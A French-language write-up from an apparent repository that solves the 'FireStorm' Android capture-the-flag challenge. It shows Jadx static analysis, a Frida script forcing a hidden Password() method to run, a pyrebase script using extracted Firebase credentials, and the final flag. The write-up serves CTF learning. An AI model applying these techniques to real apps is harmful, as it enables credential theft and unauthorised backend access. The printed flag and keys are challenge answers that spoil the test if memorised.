Ce dépôt présente la méthodologie et les scripts utilisés pour résoudre le challenge de sécurité Android FireStorm. Ce laboratoire se concentre sur l'analyse statique, l'instrumentation dynamique via Frida et l'exfiltration de données depuis une base de données Firebase.

Présentation du Challenge
L'application FireStorm contient une fonction nommée Password() qui génère dynamiquement un mot de passe pour s'authentifier auprès d'une instance Firebase. Cette fonction présente deux caractéristiques critiques pour un auditeur :

Elle n'est jamais appelée dans le flux normal d'exécution de l'application (code mort).

Elle s'appuie sur une bibliothèque native (libfirestorm.so) pour générer une partie du secret.

L'objectif est de forcer l'exécution de cette méthode pour obtenir le mot de passe, puis de l'utiliser pour récupérer le flag stocké sur Firebase.

Environnement de Travail
Appareil : Émulateur Android (AVD) Pixel 6 Pro - API 37 (x86_64).

Analyse Statique : Jadx-GUI.

Instrumentation Dynamique : Frida (version 17.9.1).

Exfiltration : Python 3 avec la bibliothèque pyrebase4.

Étape 1 : Analyse Statique
L'ouverture de l'APK dans Jadx-GUI permet d'identifier la classe principale com.pwnsec.firestorm.MainActivity. L'analyse du code source révèle la méthode suivante :

Java
public String Password() {
    String s1 = getString(R.string.s1);
    String s2 = getString(R.string.s2);
    // Appel à la fonction native
    String randomPart = generateRandomStrings(...);
    String finalPassword = s1 + s2 + randomPart;
    return finalPassword;
}
Parallèlement, l'examen du fichier res/values/strings.xml permet d'extraire les configurations Firebase nécessaires :

API Key : AIzaSyAXsK0qsx4RuLSA9C8IPSWd0eQ67HVHuJY

Email : TK757567@pwnsec.xyz

Database URL : https://firestorm-9d3db-default-rtdb.firebaseio.com

Étape 2 : Instrumentation Dynamique avec Frida
Puisque la méthode Password() n'est jamais invoquée, l'instrumentation dynamique est requise. Le script frida_firestorm.js utilise Java.choose pour rechercher une instance active de MainActivity dans la mémoire du processus et forcer l'appel de la méthode.

Script d'instrumentation (frida_firestorm.js)
JavaScript
Java.perform(function() {
    function getPassword() {
        console.log("[*] Recherche d'instances de MainActivity...");

        Java.choose('com.pwnsec.firestorm.MainActivity', {
            onMatch: function(instance) {
                console.log("[+] Instance trouvée : " + instance);
                try {
                    var pass = instance.Password();
                    console.log("[+] Mot de passe Firebase généré : " + pass);
                } catch (e) {
                    console.log("[-] Erreur : " + e);
                }
            },
            onComplete: function() {
                console.log("[*] Recherche terminée.");
            }
        });
    }
    // Délai pour permettre le chargement des bibliothèques natives
    setTimeout(getPassword, 3000);
});
Exécution
L'injection du script est réalisée avec la commande suivante :

Bash
frida -U -f com.pwnsec.firestorm -l frida_firestorm.js
Le mot de passe dynamique est alors intercepté en temps réel.

Étape 3 : Authentification et Récupération du Flag
Une fois le mot de passe obtenu, un script Python est utilisé pour s'authentifier auprès de Firebase et lire la base de données. L'authentification est nécessaire car les règles de sécurité de la Realtime Database restreignent l'accès aux utilisateurs authentifiés.

Script de récupération (get_flag.py)
Python
import pyrebase

config = {
    "apiKey": "AIzaSyAXsK0qsx4RuLSA9C8IPSWd0eQ67HVHuJY",
    "authDomain": "firestorm-9d3db.firebaseapp.com",
    "databaseURL": "https://firestorm-9d3db-default-rtdb.firebaseio.com",
    "storageBucket": "firestorm-9d3db.appspot.com",
    "projectId": "firestorm-9d3db"
}

firebase = pyrebase.initialize_app(config)
auth = firebase.auth()

email = "TK757567@pwnsec.xyz"
password = "VOTRE_MOT_DE_PASSE_FRIDA"

try:
    user = auth.sign_in_with_email_and_password(email, password)
    db = firebase.database()
    flag = db.get(user['idToken'])
    print(f"Flag récupéré : {flag.val()}")
except Exception as e:
    print(f"Erreur d'authentification : {e}")
Conclusion
Ce challenge démontre l'inefficacité de l'obscurcissement par "code mort" ou par l'utilisation de bibliothèques natives sans protection supplémentaire. L'utilisation combinée de l'analyse statique pour la reconnaissance et de Frida pour l'exécution arbitraire de code permet de contourner les restrictions logiques de l'application.

Flag final : PWNSEC{C0ngr4ts_Th4t_w45_4N_345y_P4$$w0rd_t0_G3t!!!0R!5_!t???}
